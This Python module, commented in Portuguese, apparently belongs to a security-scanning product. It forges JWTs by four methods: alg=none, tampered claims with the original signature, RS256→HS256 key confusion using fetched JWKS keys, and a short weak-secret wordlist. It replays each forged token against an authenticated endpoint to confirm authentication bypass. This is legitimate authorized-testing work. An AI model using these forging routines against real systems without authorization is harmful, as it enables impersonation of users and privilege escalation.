"""jwt_depth_probe.py — exploração de JWT além de "token presente".

Ter um JWT válido (provisionado via self-registration ou auth_config) é o
começo, não o teste. Aqui o token é FORJADO de quatro formas e cada forja é
repetida contra um endpoint que sabidamente exige autenticação (baseline sem
token = 401/403):

  1. alg=none          — payload adulterado, assinatura vazia;
  2. claim tampering   — payload adulterado, assinatura ORIGINAL mantida
                         (servidor que não verifica assinatura aceita);
  3. RS256→HS256       — confusão de algoritmo: assina com HMAC usando a chave
                         pública da aplicação (JWKS/PEM exposta) como segredo;
  4. weak HMAC secret  — brute force curto quando o token original é HS*.

Token aceito com identidade/claims adulterados = autenticação quebrada por
projeto, prova de impacto imediata (o servidor responde como a identidade
forjada). Disciplina igual aos demais probes: prova com evidência, read-only,
sem extrair dados além do necessário para demonstrar a aceitação.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from typing import Any
from urllib.parse import urlparse

import httpx

_TIMEOUT = httpx.Timeout(connect=6.0, read=12.0, write=6.0, pool=6.0)

_JWKS_PATHS = (
    "/.well-known/jwks.json", "/jwks.json", "/.well-known/jwks",
    "/encryptionkeys/jwt.pub", "/jwt.pub", "/api/jwks", "/rest/jwks",
)

# Wordlist curta e proposital — brute force limitado a segredos triviais;
# cracking extensivo fica para ferramenta dedicada sob autorização explícita.
_WEAK_SECRETS = (
    "secret", "secret123", "jwt-secret", "jwt_secret", "password", "changeme",
    "supersecret", "private", "key", "123456", "HS256", "shhhhh", "letmein",
)

_TAMPER_CLAIMS = ("role", "email", "user", "username", "sub", "id", "admin")


def _b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _parse_jwt(token: str) -> dict[str, Any] | None:
    parts = str(token or "").strip().split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except Exception:  # noqa: BLE001
        return None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None
    return {"header": header, "payload": payload, "signature": parts[2], "parts": parts}


def _tamper_payload(payload: dict[str, Any]) -> tuple[dict[str, Any], str]:
    """Adultera o primeiro claim de identidade/role encontrado; descrição da
    adulteração vai para a evidência."""
    forged = dict(payload)
    for claim in _TAMPER_CLAIMS:
        value = forged.get(claim)
        if value is None:
            continue
        if isinstance(value, bool):
            forged[claim] = not value
        elif isinstance(value, (int, float)):
            forged[claim] = value + 1
        else:
            forged[claim] = f"{value}.forged"
        return forged, f"{claim}: {value!r} → {forged[claim]!r}"
    forged["forged"] = True
    return forged, "forged: None → True"


def _encode_unsigned(header: dict[str, Any], payload: dict[str, Any]) -> str:
    head = {**header, "alg": "none"}
    return f"{_b64url_encode(json.dumps(head, separators=(',', ':')).encode())}.{_b64url_encode(json.dumps(payload, separators=(',', ':')).encode())}."


def _sign_hs256(header: dict[str, Any], payload: dict[str, Any], secret: bytes) -> str:
    head = {**header, "alg": "HS256"}
    signing_input = (
        f"{_b64url_encode(json.dumps(head, separators=(',', ':')).encode())}."
        f"{_b64url_encode(json.dumps(payload, separators=(',', ':')).encode())}"
    )
    signature = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{_b64url_encode(signature)}"


def _extract_public_keys(body: str, content_type: str) -> list[bytes]:
    """Chaves públicas candidatas de um JWKS JSON ou PEM/DER cru."""
    keys: list[bytes] = []
    text = (body or "").strip()
    if not text:
        return keys
    if text.startswith("-----BEGIN"):
        keys.append(text.encode())
        return keys
    try:
        parsed = json.loads(text)
        for jwk in list(parsed.get("keys") or []):
            # HMAC com o JWK serializado é a forma clássica da confusão quando
            # o servidor pega a chave errada (a pública) para verificar HS256.
            keys.append(json.dumps(jwk, separators=(",", ":")).encode())
    except Exception:  # noqa: BLE001
        pass
    return keys


def verify_jwt_depth(
    token: str,
    protected_url: str,
    *,
    request_fn: Any = None,
    jwks_fetch_fn: Any = None,
) -> dict[str, Any]:
    """Forja o token de 4 formas e testa aceitação no endpoint protegido.

    request_fn(method, url, headers) -> (status, body); jwks_fetch_fn(url) ->
    (status, body, content_type). Injetáveis para teste."""
    result: dict[str, Any] = {"findings": [], "attempts": 0, "attacks_tried": []}
    parsed = _parse_jwt(token)
    if not parsed:
        result["note"] = "token da sessão não é JWT"
        return result
    header, payload = parsed["header"], parsed["payload"]

    def _default_request(method: str, url: str, headers: dict[str, str]):
        with httpx.Client(timeout=_TIMEOUT, verify=False, follow_redirects=False) as client:
            resp = client.request(method, url, headers=headers)
            return resp.status_code, resp.text or ""

    def _default_jwks(url: str):
        with httpx.Client(timeout=_TIMEOUT, verify=False, follow_redirects=False) as client:
            resp = client.get(url)
            return resp.status_code, resp.text or "", resp.headers.get("content-type", "")

    request = request_fn or _default_request
    fetch_jwks = jwks_fetch_fn or _default_jwks

    base_headers = {"User-Agent": "Mozilla/5.0 (EASM-JWT-depth)"}
    status_anon, _ = request("GET", protected_url, base_headers)
    result["attempts"] += 1
    if status_anon not in (401, 403):
        result["note"] = f"endpoint não exige auth (baseline sem token = {status_anon})"
        return result
    status_real, _ = request("GET", protected_url, {**base_headers, "Authorization": f"Bearer {token}"})
    result["attempts"] += 1
    if status_real not in range(200, 300):
        result["note"] = f"token real não autentica no endpoint (status {status_real})"
        return result

    forged_payload, tamper_desc = _tamper_payload(payload)

    attempts: list[tuple[str, str, str]] = [("alg_none", _encode_unsigned(header, forged_payload), "algoritmo 'none'")]
    attempts.append(("unsigned_tamper", f"{parsed['parts'][0]}.{parsed['parts'][1]}.{parsed['signature']}".replace(
        parsed["parts"][1], _b64url_encode(json.dumps(forged_payload, separators=(",", ":")).encode())
    ), "payload adulterado com assinatura original"))

    origin = f"{urlparse(protected_url).scheme}://{urlparse(protected_url).netloc}"
    alg = str(header.get("alg") or "")
    if alg.upper().startswith("RS"):
        for path in _JWKS_PATHS:
            try:
                status, body, content_type = fetch_jwks(origin + path)
            except Exception:  # noqa: BLE001
                continue
            result["attempts"] += 1
            if status != 200:
                continue
            for key in _extract_public_keys(body, content_type):
                attempts.append(("rs256_hs256_confusion", _sign_hs256(header, forged_payload, key), f"confusão RS256→HS256 (chave de {path})"))
            if any(a[0] == "rs256_hs256_confusion" for a in attempts):
                break
    if alg.upper().startswith("HS"):
        for secret in _WEAK_SECRETS:
            candidate = _sign_hs256(header, payload, secret.encode())
            if candidate == token or candidate.rsplit(".", 1)[-1] == parsed["signature"]:
                attempts.append(("weak_secret", _sign_hs256(header, forged_payload, secret.encode()), f"segredo HMAC fraco: {secret!r}"))
                break

    for attack, forged, desc in attempts:
        result["attempts"] += 1
        result["attacks_tried"].append(attack)
        try:
            status, body = request("GET", protected_url, {**base_headers, "Authorization": f"Bearer {forged}"})
        except Exception:  # noqa: BLE001
            continue
        if status in range(200, 300):
            result["findings"].append({
                "kind": attack,
                "endpoint": protected_url,
                "evidence": (
                    f"JWT forjado ACEITO ({desc}); claim adulterado [{tamper_desc}]. "
                    f"Baseline sem token: {status_anon}; token real: {status_real}; "
                    f"forjado: {status}. Resposta: {(body or '')[:160]!r}"
                ),
                "severity": "critical",
            })
    if not result["findings"]:
        result["note"] = f"{result['attempts']} testes — servidor rejeita tokens forjados. Não comprovado."
    return result


def run_jwt_depth_for_scan(db, job, *, execution_context: str = "external") -> dict:
    """Coleta token da sessão + endpoint protegido do inventário + persiste."""
    from app.models.models import EndpointObservation, OffensiveEndpoint

    from app.services.auth_session_manager import AuthSessionManager

    result: dict[str, Any] = {"skipped": True}
    material = AuthSessionManager(db, job).get_material()
    token = ""
    for value in dict(getattr(material, "headers", {}) or {}).values():
        if str(value).lower().startswith("bearer "):
            token = str(value).split(None, 1)[1]
            break
    if not token:
        result["reason"] = "no_jwt_session_material"
        return result

    protected = (
        db.query(OffensiveEndpoint.url)
        .join(EndpointObservation, EndpointObservation.endpoint_id == OffensiveEndpoint.id)
        .filter(
            OffensiveEndpoint.scan_job_id == job.id,
            EndpointObservation.status_code.in_((401, 403)),
        )
        .order_by(OffensiveEndpoint.id.asc())
        .limit(5)
        .all()
    )
    protected_url = next((str(row[0]) for row in protected if str(row[0] or "").startswith("http")), "")
    if not protected_url:
        result["reason"] = "no_protected_endpoint_observed"
        return result

    res = verify_jwt_depth(token, protected_url)
    result = {**result, **res, "skipped": False, "protected_url": protected_url}
    created = 0
    if res.get("findings"):
        raw = [{
            "title": f"JWT forjado aceito ({f['kind']}): {f['endpoint'][:100]}",
            "severity": "critical",
            "risk_score": 9,
            "details": {
                "tool": "jwt_depth_probe", "asset": f.get("endpoint"), "matched_at": f.get("endpoint"),
                "evidence": f.get("evidence"), "owasp_category": "A07:2021 Identification and Authentication Failures",
                "verification_status": "confirmed", "vuln_family": "jwt",
                "execution_context": str(execution_context or "external"),
                "discovery_method": "forja de JWT (alg=none / tamper / confusão RS256→HS256 / segredo fraco)",
            },
        } for f in res["findings"]]
        try:
            from app.services.findings_extractor import persist_finding_dicts

            created = persist_finding_dicts(
                db, job, raw, default_tool="jwt_depth_probe",
                default_target=str(getattr(job, "target_query", "") or ""), source_item=None,
            )
        except Exception:
            pass
    result["findings_created"] = created
    return result
